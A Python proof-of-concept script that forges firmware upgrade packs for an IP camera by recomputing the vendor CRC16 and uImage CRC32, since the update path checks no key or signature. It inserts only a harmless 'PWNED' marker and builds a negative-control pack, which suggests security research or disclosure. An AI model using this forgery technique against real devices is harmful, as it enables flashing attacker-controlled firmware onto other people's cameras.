#!/usr/bin/env python3
"""Forge B10-04 upgrade packs from the official IPC_TVS_V2.7.24.bin (python3 standard library only).

  python3 -I forge.py <rootfs/bin/goahead> <official.bin> <outdir>

Outputs
  forged_ok.bin  : official pack with the uImage name field (pack offset 0x28..0x47) replaced by an
                   attacker string, uImage header CRC32 recomputed, trailing vendor CRC16 recomputed
  forged_bad.bin : same modification and header CRC32, but trailing CRC16 left untouched (negative control)
  expected.json  : sizes / MD5 of the bytes the device is expected to flash for forged_ok.bin

Pack layout (offsets in the pack):
  0x00  8-byte vendor header "IPCM", u16 type (3 = Kernel+RootFS, 4 = Bootloader), u16 must be 0
  0x08  64-byte uImage header (ih_hcrc at +0x04, ih_name at +0x20), ih_dcrc covers the kernel data
  0x48  LZMA kernel; 0xE0008 SquashFS rootfs; last 2 bytes = vendor CRC16 of everything before them

The vendor CRC16 is crc_calc16() in goahead (irda_crc16_table @0x4C9C00, CRC-16/X-25 table):
  crc = (crc >> 8) ^ table[(crc ^ byte) & 0xff], init 0.
CheckPackCurrentCRC() (goahead:0x45831c) only demands crc16(whole pack) == 0, i.e. the attacker
appends the two bytes of crc16(pack[:-2]) (little-endian).  No key, no signature anywhere.
"""
import hashlib, json, struct, sys, zlib
from pathlib import Path

goahead, official, outdir = Path(sys.argv[1]), Path(sys.argv[2]), Path(sys.argv[3])
outdir.mkdir(parents=True, exist_ok=True)


def vaddr_off(elf, va):
    """ELF32 little-endian: file offset of a virtual address (first PT_LOAD that maps it)."""
    assert elf[:4] == b'\x7fELF' and elf[4] == 1 and elf[5] == 1, 'goahead must be ELF32 LE'
    phoff, = struct.unpack_from('<I', elf, 28)
    phentsize, phnum = struct.unpack_from('<HH', elf, 42)
    for i in range(phnum):
        p_type, p_offset, p_vaddr, _, p_filesz, _, _, _ = struct.unpack_from('<8I', elf, phoff + i * phentsize)
        if p_type == 1 and p_vaddr <= va < p_vaddr + p_filesz:
            return va - p_vaddr + p_offset
    sys.exit('vaddr 0x%x not mapped' % va)


g = goahead.read_bytes()
table = struct.unpack_from('<256H', g, vaddr_off(g, 0x4C9C00))
# CRC-16/X-25 (reflected poly 0x8408) lookup table, recomputed here for comparison
ref = []
for i in range(256):
    q = i
    for _ in range(8):
        q = (q >> 1) ^ (0x8408 if q & 1 else 0)
    ref.append(q)
assert list(table) == ref, 'irda_crc16_table is not the CRC-16/X-25 table'


def crc16(data, crc=0):
    for b in data:
        crc = ((crc >> 8) ^ table[(crc ^ b) & 0xff]) & 0xffff
    return crc


off = official.read_bytes()
c_body = crc16(off[:-2])
print('official pack        : %d bytes, crc16(pack[:-2]) = 0x%04x, trailer = %s, crc16(whole) = 0x%04x'
      % (len(off), c_body, off[-2:].hex(), crc16(off)))
assert c_body == struct.unpack('<H', off[-2:])[0]
assert crc16(off) == 0
assert off[:4] == b'IPCM' and struct.unpack('<H', off[4:6])[0] == 3
assert struct.unpack('>I', off[8:12])[0] == 0x27051956
assert off[0xE0008:0xE000C] == b'shsq', 'rootfs magic'
print('official uImage name : %r' % off[0x28:0x48])

MARK = b'PWNED-JPT3815W-B10-04'
mod = bytearray(off)
mod[0x28:0x28 + len(MARK)] = MARK            # ih_name, inside the 64-byte uImage header (pack 0x08 + 0x20)
hdr = bytearray(mod[8:0x48])
hdr[4:8] = b'\0\0\0\0'                        # ih_crc = 0 while computing the header CRC
mod[12:16] = struct.pack('>I', zlib.crc32(bytes(hdr)) & 0xffffffff)

ok = bytearray(mod)
ok[-2:] = struct.pack('<H', crc16(ok[:-2]))  # trailer that makes crc16(whole pack) == 0
assert crc16(ok) == 0

bad = bytearray(mod)                          # header CRC32 fixed, CRC16 trailer still the official one
assert crc16(bad) != 0

(outdir / 'forged_ok.bin').write_bytes(ok)
(outdir / 'forged_bad.bin').write_bytes(bad)
(outdir / 'official.bin').write_bytes(off)

diff = [i for i in range(len(off)) if off[i] != ok[i]]
print('forged_ok vs official : %d differing bytes at pack offsets %s%s'
      % (len(diff), ['0x%x' % i for i in diff[:4]], ' ...' if len(diff) > 4 else ''))
payload = bytes(ok[8:-2])                     # what esndt_mtd_write_kenroot() writes (header and CRC16 stripped)
K = 0xE0000
exp = dict(mark=MARK.decode(), pack_len=len(ok), kernel_len=K, rootfs_len=len(payload) - K,
           pack_md5_ok=hashlib.md5(ok).hexdigest(), pack_md5_bad=hashlib.md5(bad).hexdigest(),
           kernel_md5=hashlib.md5(payload[:K]).hexdigest(), rootfs_md5=hashlib.md5(payload[K:]).hexdigest(),
           kernel_blocks=K // 0x10000, rootfs_blocks=-(-(len(payload) - K) // 0x10000))
(outdir / 'expected.json').write_text(json.dumps(exp, indent=1) + '\n')
print('forged_ok payload     : %d bytes -> Kernel %d + RootFS %d' % (len(payload), K, len(payload) - K))
print('expected md5 Kernel   (/dev/mtd/1 after flash) = %s' % exp['kernel_md5'])
print('expected md5 RootFS   (/dev/mtd/2 after flash) = %s' % exp['rootfs_md5'])
print('md5 forged_ok.bin = %s' % exp['pack_md5_ok'])
print('md5 forged_bad.bin = %s' % exp['pack_md5_bad'])
print('forged_ok crc16(whole) = 0x%04x ; forged_bad crc16(whole) = 0x%04x' % (crc16(ok), crc16(bad)))
